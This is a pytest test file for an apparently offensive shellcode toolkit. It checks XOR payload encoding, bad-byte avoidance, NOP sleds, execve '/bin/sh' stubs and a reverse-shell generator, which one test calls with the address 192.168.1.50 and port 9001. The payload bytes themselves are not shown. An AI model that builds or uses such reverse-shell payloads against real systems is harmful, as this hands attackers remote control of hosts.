import pytest

from zerokit import shellcode


def test_xor_roundtrip():
    data = b"the quick brown fox"
    key = b"\x13\x37"
    enc = shellcode.xor_encode(data, key)
    assert enc != data
    assert shellcode.xor_encode(enc, key) == data


def test_xor_requires_nonempty_key():
    with pytest.raises(ValueError):
        shellcode.xor_encode(b"data", b"")


def test_avoid_bytes_finds_working_key():
    data = bytes([0x00, 0x0a, 0x0d, 0x41])
    bad = b"\x00\x0a\x0d"
    key = shellcode.avoid_bytes(data, bad)
    encoded = shellcode.xor_encode(data, key)
    assert not any(b in bad for b in encoded)


def test_nop_sled_length_and_content():
    sled = shellcode.nop_sled(10)
    assert len(sled) == 10
    assert set(sled) == {0x90}


def test_nop_sled_custom_nop_non_divisible_length():
    sled = shellcode.nop_sled(7, nop=b"\x66\x90")
    assert len(sled) == 7


def test_execve_stub_is_nonempty_and_ends_in_syscall():
    assert shellcode.EXECVE_BIN_SH_X86_64.endswith(b"\x0f\x05")
    assert b"/bin//sh" in shellcode.EXECVE_BIN_SH_X86_64


def test_execve_x86_stub_ends_in_int80():
    assert shellcode.EXECVE_BIN_SH_X86.endswith(b"\xcd\x80")
    assert b"/bin" in shellcode.EXECVE_BIN_SH_X86
    assert b"//sh" in shellcode.EXECVE_BIN_SH_X86


def test_find_bad_bytes():
    data = bytes([0x00, 0x41, 0x0a, 0x42, 0x0d])
    assert shellcode.find_bad_bytes(data, b"\x00\x0a\x0d") == [0, 10, 13]


def test_reverse_shell_contains_ip_and_port_and_execve_tail():
    code = shellcode.reverse_shell_x86_64("192.168.1.50", 9001)
    assert code.endswith(shellcode.EXECVE_BIN_SH_X86_64)
    assert bytes([192, 168, 1, 50]) in code
    assert (9001).to_bytes(2, "big") in code


def test_reverse_shell_rejects_bad_ip():
    with pytest.raises(ValueError):
        shellcode.reverse_shell_x86_64("not.an.ip", 1234)


def test_reverse_shell_rejects_bad_port():
    with pytest.raises(ValueError):
        shellcode.reverse_shell_x86_64("127.0.0.1", 100000)
